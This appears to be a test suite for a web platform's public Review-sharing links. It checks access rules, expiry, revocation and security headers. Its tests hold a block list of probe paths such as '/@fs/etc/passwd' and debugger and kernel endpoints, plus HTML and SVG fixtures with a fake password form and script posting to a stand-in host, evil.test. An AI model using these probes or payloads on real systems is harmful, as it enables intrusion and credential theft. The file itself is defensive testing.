import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import crypto from 'node:crypto';
import http from 'node:http';
import path from 'node:path';
import type { Store } from '../src/store/db.js';
import { LocalObjectStore } from '../src/store/objects.js';
import { WorldRegistry } from '../src/world/registry.js';
import { WorldAccessService } from '../src/world/access.js';
import { WorldNotRunningError } from '../src/world/types.js';
import { projectScope } from '../src/platform/authorization.js';
import type { Capability } from '../src/platform/capabilities.js';
import { policyVersions } from '../src/launch/legal.js';
import { hostedGateway, type HostedGateway } from './helpers/browser.js';
import { releaseReviewArtifacts } from '../src/store/review-artifacts.js';
import { blockedPreviewPath, createReviewShare, LinkRateLimiter, PREVIEW_SHARE_DAYS, revokeReviewShare } from '../src/gateway/review-sharing.js';

// Public links to a task's Review info (wiki features/share-review-info):
// attachments as fixed snapshots on the shared-files page, live previews by a
// link on the share host that sends its visitor to a lease of its own while the
// action's server runs: the app alone, with nothing of tavya's around it.

/** What no page on the preview domain may carry: tavya's name, logo, styles or sign-in. */
const expectUnbranded = (body: string) => {
  expect(body).not.toMatch(/tavya|karmax|krmax/i);
  expect(body).not.toMatch(/<img|<link|<script|<form|<iframe/i);
  expect(body).not.toMatch(/login|sign[ -]?in|signup|join/i);
};

describe('which paths a shared preview refuses', () => {
  it('blocks the known development consoles and file servers, however written', () => {
    for (const blocked of ['/@fs/etc/passwd', '/@id/virtual:x', '/__vite_ping', '/console', '/console/', '/?__debugger__=yes&cmd=resource',
      '/x?__debugger__=1', '/api/terminals', '/api/terminals/1', '/api/kernels', '/api/kernels/abc/channels', '/terminals/websocket/1',
      '/json', '/json/', '/json/list', '/json/version', '/json/new', '/json/protocol', '/json/activate/abc', '/json/close/abc', '/%40fs/etc/passwd', '/%40FS/x', '//@fs/x', '/a/../@fs/x', '/a/%2e%2e/@fs/x', '/CONSOLE',
      '/%2540fs/x'.replace('%25', '%'), '/api//kernels', '/\\@fs/x'])
      expect(blockedPreviewPath(blocked), blocked).toBe(true);
  });
  it('lets the app itself through', () => {
    for (const allowed of ['/', '/app', '/src/main.ts', '/@vite/client', '/node_modules/.vite/deps/react.js', '/consoles', '/api/kernel-info',
      '/jsonp', '/static/json/data.json', '/?q=console', '/assets/@fs.png', '/json/data', '/json/users/1', '/console/logs', '/admin/console'])
      expect(blockedPreviewPath(allowed), allowed).toBe(false);
  });
});

describe('a preview link\'s visitor and the computer', () => {
  /** A cloud world with `held` leases on it, and what admission and opening did. */
  const service = (held: number) => {
    const calls = { acquired: 0, opened: [] as unknown[] };
    const handle = { kind: 'e2b', id: 'w', root: '/w', branch: 'b', base: 'main', meta: { projectId: 'p' } };
    const store = { currentWorld: async () => handle, activeWorldLeaseCount: async () => held, setWorldState: async () => {},
      getProject: async () => ({ id: 'p' }), getTask: async () => ({ params: {} }) };
    const worlds = { get: () => ({ capabilities: { remote: true } }), holdAccess: async () => () => {},
      withOperation: async (_id: string, run: () => Promise<unknown>) => run(),
      open: async (_h: unknown, options: unknown) => { calls.opened.push(options); return { handle }; }, hasActiveAccess: async () => true };
    const runners = { acquire: async () => { calls.acquired++; return { leaseId: 'r' }; }, release: async () => {} };
    return { access: new WorldAccessService(store as any, worlds as any, runners as any), handle, calls };
  };
  it('rides on the running server\'s lease without waking anything', async () => {
    const { access, handle, calls } = service(1);
    await (await access.open('t', handle as any, { wake: false, borrowOnly: true })).release();
    expect(calls).toEqual({ acquired: 0, opened: [{ wake: false }] });
  });
  it('admits no runner and opens nothing when no one holds the computer', async () => {
    const { access, handle, calls } = service(0);
    await expect(access.open('t', handle as any, { wake: false, borrowOnly: true })).rejects.toBeInstanceOf(WorldNotRunningError);
    expect(calls).toEqual({ acquired: 0, opened: [] });
  });
});

describe('a preview link\'s request budget', () => {
  it('allows a burst, then refills at its rate, per link', () => {
    const limiter = new LinkRateLimiter(3, 1);
    expect([limiter.take('a', 0), limiter.take('a', 0), limiter.take('a', 0)]).toEqual([0, 0, 0]);
    expect(limiter.take('a', 0)).toBe(1);
    expect(limiter.take('b', 0)).toBe(0);
    expect(limiter.take('a', 1_000)).toBe(0);
    expect(limiter.take('a', 1_000)).toBeGreaterThan(0);
  });
});

describe('sharing a task\'s Review info', () => {
  let g: HostedGateway;
  let store: Store;
  let objects: LocalObjectStore;
  let url = '';
  const saved = { origin: process.env.KARMAX_PREVIEW_ORIGIN, legacy: process.env.KARMAX_LEGACY_PREVIEW_ORIGIN, publicUrl: process.env.KARMAX_PUBLIC_URL };
  const SHARE_HOST = 'share.usercontent.test';
  let project: Awaited<ReturnType<Store['createProject']>>;
  let task: Awaited<ReturnType<Store['createTask']>>;
  let executionId = '';
  const tokenOf: Record<string, string> = {};
  /** What the world's server was asked. */
  const upstream: Array<{ port: number; path: string; headers: Record<string, string> }> = [];
  /** How the gateway opened the world each time, and whether it is parked now. */
  const opens: Array<{ wake?: boolean } | undefined> = [];
  let parked = false;

  /** One request with an explicit Host, as Caddy forwards it. */
  const send = (requestPath: string, host: string, options: { method?: string; headers?: Record<string, string>; body?: string } = {}) =>
    new Promise<{ status: number; headers: http.IncomingHttpHeaders; body: string }>((resolve, reject) => {
      const target = new URL(url);
      const request = http.request({ host: target.hostname, port: target.port, path: requestPath, method: options.method ?? 'GET',
        headers: { host, accept: 'text/html', ...options.headers } }, (response) => {
        let body = '';
        response.on('data', (chunk) => { body += chunk; });
        response.on('end', () => resolve({ status: response.statusCode ?? 0, headers: response.headers, body }));
      });
      request.on('error', reject);
      request.end(options.body);
    });
  /** An API call as a bearer token, or (`cookie:…`) as a person's signed-in browser. */
  const api = (route: string, token: string, method = 'GET', body?: unknown) => send(route, new URL(url).host, {
    method, headers: { ...(token.startsWith('cookie:') ? { cookie: token.slice(7), origin: url } : { authorization: `Bearer ${token}` }),
      'content-type': 'application/json', accept: 'application/json' },
    ...(body === undefined ? {} : { body: JSON.stringify(body) }) }).then((reply) => {
    let json: any; try { json = reply.body ? JSON.parse(reply.body) : undefined; } catch { json = undefined; }
    return { ...reply, json };
  });
  const sharesOf = () => `/api/tasks/${task.id}/review-shares`;
  const setPolicy = (enabled: boolean) => store.kvSet(`conversation-sharing:organization:${project.organizationId}`, enabled ? 'enabled' : 'disabled');
  const signIn = async (email: string, password: string) => {
    const response = await fetch(`${url}/api/auth/sign-in/email`, { method: 'POST',
      headers: { origin: url, 'content-type': 'application/json', 'x-forwarded-for': `192.0.2.${Math.floor(Math.random() * 200) + 2}` },
      body: JSON.stringify({ email, password }) });
    if (response.status !== 200) throw new Error(`sign-in ${response.status}: ${await response.text()}`);
    return `cookie:${response.headers.get('set-cookie')?.match(/better-auth\.session_token=[^;]+/)?.[0] ?? ''}`;
  };

  beforeAll(async () => {
    process.env.KARMAX_PREVIEW_ORIGIN = 'https://usercontent.test';
    delete process.env.KARMAX_LEGACY_PREVIEW_ORIGIN;
    delete process.env.KARMAX_PUBLIC_URL;
    const worlds = new WorldRegistry();
    let world: any;
    // The world's server: it records what reached it, and tries to set a cookie and refuse framing.
    (worlds as any).open = async (_handle: unknown, options?: { wake?: boolean }) => {
      opens.push(options);
      if (parked && options?.wake === false) throw new WorldNotRunningError();
      return {
      handle: world,
      fetchPort: async (port: number, requestPath: string, request: { headers?: Record<string, string> } = {}) => {
        upstream.push({ port, path: requestPath, headers: { ...request.headers } });
        return { status: 200, headers: { 'content-type': 'text/html', 'set-cookie': 'session=app; Domain=usercontent.test', 'x-frame-options': 'DENY' },
          body: Buffer.from('<h1>Checkout</h1>') };
      },
      };
    };
    g = await hostedGateway(({ directory }) => {
      objects = new LocalObjectStore(path.join(directory, 'objects'));
      return { worlds, objects };
    });
    store = g.store;
    url = g.url;
    const password = 'long-fixture-password';
    const { user, organization } = await g.owner({ name: 'Ada', email: 'ada@example.test', password, organization: 'Acme' });
    await store.setOrganizationPlan(organization.id, 'team');
    project = await store.createProject('Sharing Review', undefined, organization.id);
    // Another member who may share the task but not run its Review actions, and one who only reads it.
    const people: Record<string, Capability[]> = { sharer: ['task:read', 'task:conversation:share'], viewer: ['task:read'] };
    for (const [name, capabilities] of Object.entries(people)) {
      const member = await g.identity.createUser({ name, email: `${name}@example.test`, password });
      await store.setOrganizationMembership(organization.id, member.id, 'member');
      await store.recordPolicyAcceptance({ userId: member.id, context: 'signup', versions: policyVersions('signup') });
      await g.authorization.grant('system:test', { principalId: `user:${member.id}`, scopeKey: projectScope(project.id), profileId: 'maintainer', capabilities });
      tokenOf[name] = await signIn(`${name}@example.test`, password);
    }
    tokenOf.person = await signIn(user.email, password);
    task = await store.createTask({ projectId: project.id, title: 'Checkout', workflow: 'just-do', workflowVersion: '1', params: { prompt: '' } });
    world = { kind: 'e2b', id: task.id, root: '/home/user/w', branch: 'task', base: 'main' };
    await store.registerWorld(world, project.id);
    await store.saveView(task.id, { taskId: task.id, title: 'Checkout', workflow: 'just-do', stage: 'review', status: 'waiting', messages: [], state: {},
      world, reviewInfo: { actions: [
        { kind: 'run', label: 'Run the app', command: 'npm run dev', server: true, openUrls: ['http://localhost:5173/app?x=1'] },
        { kind: 'run', label: 'Tests', command: 'npm test' },
        { kind: 'open', label: 'Screenshot', target: 'shot.png' },
      ] } } as any);
    await setPolicy(true);
    // The app's server, running in the world's current generation.
    executionId = 'execution_app';
    await store.createExecution({ id: executionId, organizationId: project.organizationId!, projectId: project.id, taskId: task.id,
      worldId: task.id, generation: 1, kind: 'review-action', label: 'Run the app', command: 'npm run dev', server: true, openUrls: [] } as any);
    await store.setExecutionRunning(executionId);
    // A saved attachment the Review shows.
    const bytes = Buffer.from('PNGBYTES');
    await objects.put('artifacts/shot', bytes);
    await store.savePromotedArtifact({ id: 'review-shot', organizationId: project.organizationId!, projectId: project.id, taskId: task.id,
      objectKey: 'artifacts/shot', sha256: crypto.createHash('sha256').update(bytes).digest('hex'), bytes: bytes.length,
      mediaType: 'image/png', name: 'shot.png', createdAt: Date.now() } as any);
    await store.kvSet(`review-artifacts:${task.id}`, JSON.stringify({ shot: 'review-shot' }));
    // Automations: a token minted for a system principal, one for a user principal (not their session), and the task's agent.
    tokenOf.system = (await g.tokens.mintPrincipal('system:automation', ['task:*'], project.id)).token;
    tokenOf.userBearer = (await g.tokens.mintPrincipal(`user:${user.id}`, ['task:*'], project.id)).token;
    tokenOf.agent = (await g.tokens.mint({ taskId: task.id, profileId: 'developer', principal: `user:${user.id}`, ceiling: ['*'], grantorCaps: ['*'],
      projectId: project.id })).token;
  });

  afterAll(async () => {
    await g?.close();
    for (const [name, value] of [['KARMAX_PREVIEW_ORIGIN', saved.origin], ['KARMAX_LEGACY_PREVIEW_ORIGIN', saved.legacy], ['KARMAX_PUBLIC_URL', saved.publicUrl]] as const) {
      if (value === undefined) delete process.env[name]; else process.env[name] = value;
    }
  });

  it('lets only a person who may run the app make a preview link, never an agent', async () => {
    const body = { kind: 'preview', label: 'Run the app', acknowledged: true };
    const agent = await api(sharesOf(), tokenOf.agent!, 'POST', body);
    expect(agent.status, JSON.stringify(agent.json)).toBe(403);
    expect(agent.json.error).toMatch(/person/);
    for (const automation of [tokenOf.system!, tokenOf.userBearer!]) {
      const refused = await api(sharesOf(), automation, 'POST', body);
      expect(refused.status, refused.body).toBe(403);
    }
    // Sharing the task, but not running its Review actions.
    const sharerOnly = await api(sharesOf(), tokenOf.sharer!, 'POST', body); expect(sharerOnly.status, sharerOnly.body).toBe(403);
    expect((await api(sharesOf(), tokenOf.viewer!, 'POST', body)).status).toBe(403);
    const viewerAttempt = await api(sharesOf(), tokenOf.viewer!, 'GET'); expect(viewerAttempt.status, viewerAttempt.body).toBe(200);
    const tests = await api(sharesOf(), tokenOf.person!, 'POST', { ...body, label: 'Tests' }); expect(tests.status, JSON.stringify(tests.json)).toBe(404);
    const state = await api(sharesOf(), tokenOf.agent!);
    expect(state.json).toMatchObject({ canShare: true, canSharePreview: false });
    expect((await api(sharesOf(), tokenOf.person!)).json).toMatchObject({ canShare: true, canSharePreview: true });
  });

  let previewLink = '';
  it('asks once to confirm what a preview link gives away, and lasts a day by default', async () => {
    const first = await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'preview', label: 'Run the app' });
    expect(first.status).toBe(400);
    expect(first.json.acknowledge).toBe(true);
    expect((await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'preview', label: 'Run the app', acknowledged: true, days: 3 })).status).toBe(400);
    const before = Date.now();
    const made = await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'preview', label: 'Run the app', acknowledged: true });
    expect(made.status).toBe(200);
    expect(made.json).toMatchObject({ kind: 'preview', label: 'Run the app', live: true, acknowledged: true, days: [...PREVIEW_SHARE_DAYS] });
    expect(made.json.url).toMatch(/^https:\/\/share\.usercontent\.test\/p\/[A-Za-z0-9_-]{43}$/);
    expect(made.json.expiresAt - before).toBeGreaterThanOrEqual(24 * 60 * 60_000 - 1000);
    expect(made.json.expiresAt - before).toBeLessThanOrEqual(24 * 60 * 60_000 + 5000);
    previewLink = new URL(made.json.url).pathname;
    // Once confirmed, never asked again; one link per item.
    const again = await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'preview', label: 'Run the app' });
    expect(again.json.url).toBe(made.json.url);
    expect((await api(`${sharesOf()}?key=${encodeURIComponent('preview:Run the app')}`, tokenOf.viewer!)).json.url).toBe(made.json.url);
  });

  let leaseHost = '';
  /** Where the link sends its visitor now. */
  const follow = async () => {
    const page = await send(previewLink, SHARE_HOST);
    expect(page.status, page.body).toBe(302);
    return new URL(page.headers.location!);
  };
  it('sends the visitor to the app itself, on a lease of its own, with nothing of tavya around it', async () => {
    const page = await send(previewLink, SHARE_HOST);
    expect(page.status).toBe(302);
    expect(page.body).toBe('');
    expect(page.headers['cache-control']).toBe('no-store');
    expect(page.headers['referrer-policy']).toBe('no-referrer');
    expect(page.headers['set-cookie']).toBeUndefined();
    const app = new URL(page.headers.location!);
    expect(app.href).toMatch(/^https:\/\/p-[a-f0-9]{24}\.usercontent\.test\/app\?x=1$/);
    leaseHost = app.host;
    const lease = (await store.listPreviewLeases(task.id)).find((candidate) => candidate.hostname === leaseHost)!;
    expect(lease).toMatchObject({ public: true, port: 5173, createdBy: expect.stringMatching(/^share:/) });
    expect(lease.tokenHash).toBeUndefined();
    expect(lease.runnerLeaseId).toBeUndefined();
    // The link again reuses the lease: one host per link.
    expect((await follow()).host).toBe(leaseHost);
    // There, the app's own page is the whole response: nothing added around it.
    const reply = await send('/app?x=1', leaseHost);
    expect(reply.body).toBe('<h1>Checkout</h1>');
  });

  it('passes no cookies either way, and lets nobody else frame the app', async () => {
    upstream.length = 0;
    const reply = await send('/app?x=1', leaseHost, { headers: { cookie: 'kmx_preview_abc=secret; session=visitor' } });
    expect(reply.status).toBe(200);
    expect(reply.body).toBe('<h1>Checkout</h1>');
    expect(upstream).toHaveLength(1);
    expect(upstream[0]).toMatchObject({ port: 5173, path: '/app?x=1' });
    expect(Object.keys(upstream[0]!.headers).map((name) => name.toLowerCase())).not.toContain('cookie');
    expect(reply.headers['set-cookie']).toBeUndefined();
    expect(reply.headers['x-frame-options']).toBeUndefined();
    expect(reply.headers['content-security-policy']).toBe("frame-ancestors 'self'");
  });

  it('answers 403 for development consoles and file servers, without asking the app', async () => {
    upstream.length = 0;
    for (const blocked of ['/@fs/etc/passwd', '/@id/x', '/__vite_ping', '/console', '/?__debugger__=yes&cmd=resource', '/api/terminals',
      '/api/kernels', '/terminals/websocket/1', '/json/list', '/%40fs/etc/passwd']) {
      const reply = await send(blocked, leaseHost);
      expect(reply.status, blocked).toBe(403);
    }
    expect(upstream).toHaveLength(0);
  });

  it('shows "not running" while the server is stopped, and the app again once it runs', async () => {
    await store.finishExecution(executionId, 0, 'succeeded');
    const page = await send(previewLink, SHARE_HOST);
    expect(page.status).toBe(200);
    expect(page.body).toContain('Not running right now');
    expect(page.body).toContain(`<a href="${previewLink}">Try again</a>`);
    expectUnbranded(page.body);
    expect(page.headers['content-security-policy']).toBe("default-src 'none'; style-src 'unsafe-inline'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'");
    // The lease stops answering too (after its short check cache), even if something else now listens on the port.
    await new Promise((resolve) => setTimeout(resolve, 3_100));
    upstream.length = 0;
    const stopped = await send('/app', leaseHost);
    expect(stopped.status).toBe(404);
    // A visitor already on the app's host gets the same plain page, and a way back to the link.
    expect(stopped.body).toContain('Not running right now');
    expect(stopped.body).toContain(`<a href="https://${SHARE_HOST}${previewLink}">Try again</a>`);
    expectUnbranded(stopped.body);
    expect(stopped.headers['content-security-policy']).toContain("frame-ancestors 'none'");
    // The app's own requests get JSON, as before.
    const fetched = await send('/api/cart', leaseHost, { headers: { accept: 'application/json' } });
    expect(fetched.status).toBe(404);
    expect(JSON.parse(fetched.body)).toEqual({ error: 'preview stopped' });
    expect(upstream).toHaveLength(0);
    expect((await api(`${sharesOf()}?key=${encodeURIComponent('preview:Run the app')}`, tokenOf.person!)).json.live).toBe(false);
    executionId = 'execution_app_2';
    await store.createExecution({ id: executionId, organizationId: project.organizationId!, projectId: project.id, taskId: task.id,
      worldId: task.id, generation: 1, kind: 'review-action', label: 'Run the app', command: 'npm run dev', server: true, openUrls: [] } as any);
    await store.setExecutionRunning(executionId);
    await new Promise((resolve) => setTimeout(resolve, 3_100));
    expect((await follow()).host).toBe(leaseHost);
    expect((await send('/app', leaseHost)).status).toBe(200);
  });

  it('never wakes a parked computer, even while its server is recorded as running', async () => {
    opens.length = 0;
    upstream.length = 0;
    parked = true;
    try {
      const reply = await send('/app', leaseHost);
      expect(reply.status).toBe(404);
      expect(reply.body).toContain('Not running right now');
      expectUnbranded(reply.body);
      expect(upstream).toHaveLength(0);
      expect(opens.length).toBeGreaterThan(0);
      expect(opens.every((options) => options?.wake === false)).toBe(true);
    } finally { parked = false; }
    expect((await send('/app', leaseHost)).status).toBe(200);
  });

  it('stops answering when sharing is turned off, and again when on', async () => {
    await setPolicy(false);
    expect((await send(previewLink, SHARE_HOST)).status).toBe(404);
    expect((await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'file', artifact: 'review-shot' })).status).toBe(409);
    await setPolicy(true);
    expect((await send(previewLink, SHARE_HOST)).status).toBe(302);
  });

  it('expires', async () => {
    const key = `review-share-index:${task.id}:preview:Run the app`;
    const id = (await store.kvGet(key))!;
    const record = JSON.parse((await store.kvGet(`review-share:${id}`))!);
    await store.kvSet(`review-share:${id}`, JSON.stringify({ ...record, expiresAt: Date.now() - 1 }));
    const page = await send(previewLink, SHARE_HOST);
    expect(page.status).toBe(404);
    expect(page.body).toContain('Link unavailable');
    expectUnbranded(page.body);
    await new Promise((resolve) => setTimeout(resolve, 3_100));
    const expired = await send('/app', leaseHost);
    expect(expired.status).toBe(404);
    expect(expired.body).toContain('Link unavailable');
    expect(expired.body).not.toContain('Try again');
    expectUnbranded(expired.body);
    // Sharing again makes a new link.
    const fresh = await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'preview', label: 'Run the app', days: 7 });
    expect(fresh.status).toBe(200);
    expect(new URL(fresh.json.url).pathname).not.toBe(previewLink);
    expect(fresh.json.expiresAt - Date.now()).toBeGreaterThan(6.9 * 24 * 60 * 60_000);
    previewLink = new URL(fresh.json.url).pathname;
    leaseHost = (await follow()).host;
    expect((await send('/app', leaseHost)).status).toBe(200);
  });

  it('is revoked at once, lease and all', async () => {
    expect((await api(`${sharesOf()}?key=${encodeURIComponent('preview:Run the app')}`, tokenOf.viewer!, 'DELETE')).status).toBe(403);
    const revoked = await api(`${sharesOf()}?key=${encodeURIComponent('preview:Run the app')}`, tokenOf.person!, 'DELETE');
    expect(revoked.status).toBe(200);
    expect((await send(previewLink, SHARE_HOST)).status).toBe(404);
    const gone = await send('/app', leaseHost);
    expect(gone.status).toBe(404);
    expect(gone.body).toContain('Link unavailable');
    expectUnbranded(gone.body);
    expect((await store.listPreviewLeases(task.id)).filter((lease) => lease.createdBy.startsWith('share:') && !lease.revokedAt)).toEqual([]);
  });

  it('answers the TLS ask for the share host', async () => {
    expect((await send(`/api/tls/preview-allow?domain=${SHARE_HOST}`, '127.0.0.1')).status).toBe(204);
  });

  it('shares an attachment as a fixed snapshot on the shared-files page, agents included', async () => {
    expect((await api(sharesOf(), tokenOf.viewer!, 'POST', { kind: 'file', artifact: 'review-shot' })).status).toBe(403);
    expect((await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'file', artifact: 'review-other' })).status).toBe(404);
    const made = await api(sharesOf(), tokenOf.agent!, 'POST', { kind: 'file', artifact: 'review-shot' });
    expect(made.status).toBe(200);
    expect(made.json).toMatchObject({ kind: 'file', name: 'shot.png', artifact: 'review-shot' });
    expect(made.json.url).toMatch(/^\/share\/files\/[A-Za-z0-9_-]{43}$/);
    const id = made.json.url.split('/').pop();
    const page = await send(made.json.url, new URL(url).host);
    expect(page.status).toBe(200);
    // Shown on the shared-files page, under its header (only inert views there: wiki features/share-review-info).
    expect(page.body).toContain('class="topbar shared-topbar"');
    expect(page.body).toContain('data-kind="file"');
    const node = await send(`/api/shared-files/${id}`, new URL(url).host, { headers: { accept: 'application/json' } });
    expect(JSON.parse(node.body)).toMatchObject({ path: 'shot.png', kind: 'file', size: 8, shared: { kind: 'file' } });
    const raw = await send(`/api/shared-files/${id}/raw?path=`, new URL(url).host);
    expect(raw.status).toBe(200);
    expect(raw.body).toBe('PNGBYTES');
    expect(raw.headers['content-type']).toBe('image/png');
    expect(raw.headers['set-cookie']).toBeUndefined();
    // The Review moves on: the link keeps its copy; revoking frees it.
    await store.kvSet(`review-artifacts:${task.id}`, JSON.stringify({}));
    expect(await releaseReviewArtifacts(store, objects, task.id, ['review-shot'])).toEqual([]);
    expect((await send(`/api/shared-files/${id}/raw?path=`, new URL(url).host)).body).toBe('PNGBYTES');
    expect((await api(`${sharesOf()}?key=${encodeURIComponent('file:review-shot')}`, tokenOf.person!, 'DELETE')).status).toBe(200);
    expect(await store.getPromotedArtifact('review-shot')).toBeUndefined();
    expect((await send(made.json.url, new URL(url).host)).status).toBe(404);
  });

  it('serves an attachment that could run script or draw a form (HTML, SVG) only as a download, never as a page at tavya.io', async () => {
    const save = async (id: string, name: string, mediaType: string, text: string) => {
      const bytes = Buffer.from(text);
      await objects.put(`artifacts/${id}`, bytes);
      await store.savePromotedArtifact({ id, organizationId: project.organizationId!, projectId: project.id, taskId: task.id,
        objectKey: `artifacts/${id}`, sha256: crypto.createHash('sha256').update(bytes).digest('hex'), bytes: bytes.length,
        mediaType, name, createdAt: Date.now() } as any);
    };
    const login = '<form action="https://evil.test"><input name="password" type="password"></form><script>fetch("https://evil.test")</script>';
    await save('review-page', 'report.html', 'text/html', `<!doctype html>${login}`);
    await save('review-drawing', 'chart.svg', 'image/svg+xml', `<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("https://evil.test")</script></svg>`);
    await store.kvSet(`review-artifacts:${task.id}`, JSON.stringify({ page: 'review-page', drawing: 'review-drawing' }));
    for (const [artifact, type, name] of [['review-page', 'text/html', 'report.html'], ['review-drawing', 'image/svg+xml', 'chart.svg']] as const) {
      const made = await api(sharesOf(), tokenOf.person!, 'POST', { kind: 'file', artifact });
      expect(made.status, made.body).toBe(200);
      const id = made.json.url.split('/').pop();
      for (const query of ['', '&download=1']) {
        const raw = await send(`/api/shared-files/${id}/raw?path=${query}`, new URL(url).host);
        expect(raw.status).toBe(200);
        // Its type stays (so the page can still draw an SVG as an <img>), but a browser never opens it as a page.
        expect(raw.headers['content-type']).toBe(type);
        expect(raw.headers['content-disposition']).toBe(`attachment; filename="${name}"`);
        expect(raw.headers['content-security-policy']).toBe("sandbox; default-src 'none'");
      }
      expect((await api(`${sharesOf()}?key=${encodeURIComponent(`file:${artifact}`)}`, tokenOf.person!, 'DELETE')).status).toBe(200);
    }
  });

  it('lists a task\'s links for whoever reads the task', async () => {
    await store.kvSet(`review-artifacts:${task.id}`, JSON.stringify({}));
    const list = await api(sharesOf(), tokenOf.viewer!);
    expect(list.status).toBe(200);
    expect(list.json).toMatchObject({ enabled: true, canShare: false, canSharePreview: false, shares: [] });
  });

  it('keeps one link per item and replaces an expired one (store level)', async () => {
    const a = await createReviewShare(store, { kind: 'preview', taskId: task.id, label: 'Run the app' }, 1_000);
    expect(a.expiresAt).toBe(1_000 + 24 * 60 * 60_000);
    expect((await createReviewShare(store, { kind: 'preview', taskId: task.id, label: 'Run the app', days: 30 }, 2_000)).id).toBe(a.id);
    const b = await createReviewShare(store, { kind: 'preview', taskId: task.id, label: 'Run the app' }, a.expiresAt! + 1);
    expect(b.id).not.toBe(a.id);
    await expect(createReviewShare(store, { kind: 'preview', taskId: task.id, label: 'Run the app', days: 2 }, b.expiresAt! + 1)).rejects.toThrow(/days/);
    expect((await revokeReviewShare(store, task.id, b.key))?.id).toBe(b.id);
    expect(await store.kvGet(`review-share:${b.id}`)).toBeUndefined();
  });
});
